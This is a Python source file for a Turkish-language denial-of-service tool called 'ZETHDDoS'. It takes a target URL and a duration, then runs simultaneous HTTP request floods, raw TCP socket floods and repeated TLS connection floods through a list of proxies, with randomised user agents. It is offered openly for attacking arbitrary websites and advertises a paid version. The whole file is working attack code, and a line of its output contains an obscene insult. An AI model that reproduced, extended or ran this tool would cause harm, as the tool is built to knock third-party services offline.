import asyncio
import aiohttp
from fake_useragent import UserAgent
import random
import time
import socket
import ssl
import logging
import urllib3

# Loglama ayarı
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')

class ZETHDDoSElite:
    def __init__(self, target_url, proxies_file="proxies.txt", duration=60, num_proxies=5):
        self.target_url = target_url
        self.proxies_file = proxies_file
        self.duration = duration
        self.num_proxies = num_proxies
        self.proxy_list = []
        self.load_proxies()
        
        # Fake User-Agent
        self.ua = UserAgent()
        
        # Hedef bilgilerini parse et
        self.host = target_url.replace("https://", "").replace("http://", "").split(":")[0]
        self.port = 443 if "https" in target_url else 80
        self.path = "/"
        if ":" in target_url.split("//")[1]:
            self.host = target_url.split("//")[1].split(":")[0]
            try:
                self.port = int(target_url.split("//")[1].split(":")[1].split("/")[0])
            except:
                self.port = 443 if "https" in target_url else 80
        
        self.path = "/" + "/".join(target_url.split("//")[1].split("/")[1:]) if "/" in target_url.split("//")[1].split("/")[1:] else "/"

    def load_proxies(self):
        try:
            with open(self.proxies_file, 'r') as f:
                self.proxy_list = [line.strip() for line in f if line.strip()]
            # Eğer proxy sayısı istenen sayidan azsa, listeyi tekrar et
            while len(self.proxy_list) < self.num_proxies:
                self.proxy_list.extend(self.proxy_list)
            self.proxy_list = self.proxy_list[:self.num_proxies]
            
            print(f"✅ {len(self.proxy_list)} proxy yüklendi ZethDDoS Başlatılıyor.")
        except FileNotFoundError:
            print("⚠️ Uyarı: proxies.txt bulunamadı. Direkt modda çalışacak Dcde Gelip Ağlarsan Çalışmıyo diye ananı sikerim.")
            self.proxy_list = [""] * self.num_proxies

    async def http_flood(self, session, proxy=None):
        """HTTP Flood: Yüksek hacimli HTTP istekleri."""
        headers = {
            "User-Agent": self.ua.random,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "DNT": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
            "TE": "trailers"
        }
        
        proxy_url = f"http://{proxy}" if proxy else None
        
        try:
            # Çok kısa timeout, sunucuyu bekletmeden yeni istek at
            async with session.get(self.target_url, headers=headers, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=2)) as response:
                pass
        except Exception:
            pass

    async def tcp_flood(self, proxy=None):
        """TCP Flood: Doğrudan TCP paketleri ile sunucunun yığınını doldurur."""
        # Socket oluştur
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        
        # Proxy varsa SOCKS5 veya HTTP proxy kullanımı burada daha karmaşıktır, 
        # basitlik için direkt TCP connection yapacağız (proxy olmadan) 
        # veya proxy IP'sine bağlanacağız.
        # Not: Python'da doğrudan SOCKS5 proxy ile raw socket çok zordur.
        # Bu yüzden bu modda proxy IP'sine direkt bağlanıyoruz.
        
        try:
            if proxy:
                ip, port = proxy.split(":")
                port = int(port)
                sock.connect((ip, port))
            else:
                sock.connect((self.host, self.port))
            
            # Sürekli veri gönder (Sunucuyu meşgul et)
            while True:
                data = f"GET / HTTP/1.1\r\nHost: {self.host}\r\nUser-Agent: {self.ua.random}\r\n\r\n".encode('utf-8')
                sock.send(data)
                # Küçük bir uyku, CPU'yu tamamen yakmadan devam et
                await asyncio.sleep(0.01)
                
        except Exception:
            pass
        finally:
            try:
                sock.close()
            except:
                pass

    async def ssl_flood(self, proxy=None):
        """SSL Flood: SSL El Sıkışmasını zorlayarak CPU'yu tüketir."""
        context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        
        try:
            if proxy:
                # Basit HTTP proxy üzerinden SSL handshake
                # Not: Bu kısım proxy türüne göre değişir, burada varsayılan HTTP proxy kullanılıyor.
                # Daha gelişmiş bir SOCKS5 proxy desteği için 'socks' kütüphanesi gerekebilir.
                pass
            
            # Direkt hedefe SSL bağlantısı dene
            loop = asyncio.get_event_loop()
            reader, writer = await asyncio.open_connection(self.host, self.port, ssl=context)
            
            # Sürekli SSL handshake yap
            while True:
                # Veri gönder
                data = b"GET / HTTP/1.1\r\nHost: " + self.host.encode() + b"\r\n\r\n"
                writer.write(data)
                await writer.drain()
                await asyncio.sleep(0.01)
                
        except Exception:
            pass
        finally:
            try:
                writer.close()
            except:
                pass

    async def run_proxy_task(self, proxy, index):
        """Her proxy için ayrı bir görev başlat."""
        print(f" ZethDDoS {index+1} ({proxy}) Proxysi İle  başlatıldı...")
        
        # Connector oluştur (Event loop içinde)
        connector = aiohttp.TCPConnector(limit=0, limit_per_host=0, force_close=False)
        
        async with aiohttp.ClientSession(connector=connector) as session:
            start_time = time.time()
            while True:
                elapsed = time.time() - start_time
                if elapsed >= self.duration:
                    break
                
                # Her proxy aynı anda 3 farklı saldırı türü yapar
                # 1. HTTP Flood
                await self.http_flood(session, proxy)
                
                # 2. TCP Flood (Ayrı bir socket ile)
                await self.tcp_flood(proxy)
                
                # 3. SSL Flood (Ayrı bir socket ile)
                await self.ssl_flood(proxy)
                
                # Çok kısa bekle, hızı artırmak için
                await asyncio.sleep(0.001)

    async def attack(self):
        """Ana saldırı yöneticisi."""
        print("="*50)
        print("   ZETHDDoS")
        print("="*50)
        print(f"🎯 Hedef: {self.target_url}")
        print(f"🌐 Proxy Sayısı: {len(self.proxy_list)}")
        print(f"⏱️ Süre: {self.duration} saniye")
        print(f"⚡ Mod:Ücretsiz DDoS Modu Paralı Olanı İçin Dc:zethcxn")
        print("-" * 50)
        
        # Tüm proxyleri eş zamanlı başlat
        tasks = []
        for i, proxy in enumerate(self.proxy_list):
            tasks.append(asyncio.create_task(self.run_proxy_task(proxy, i)))
        
        # Tüm görevleri tamamla
        await asyncio.gather(*tasks)
        
        print("\n" + "="*50)
        print("🏁 Saldırı Tamamlandı!, Site Çöktü Yada Yavaşladı.")
        print("="*50)

def main():
    print("="*50)
    print("   ZETHDDoS Kurulumu")
    print("="*50)
    
    target = input("Hedef URL girin (örn: https://example.com): ").strip()
    if not target.startswith("http"):
        target = "https://" + target
    
    try:
        duration = int(input("Saldırı süresi (saniye): "))
    except ValueError:
        duration = 60
        
    ddos = ZETHDDoSElite(target, duration=duration, num_proxies=5)
    asyncio.run(ddos.attack())

if __name__ == "__main__":
    main()
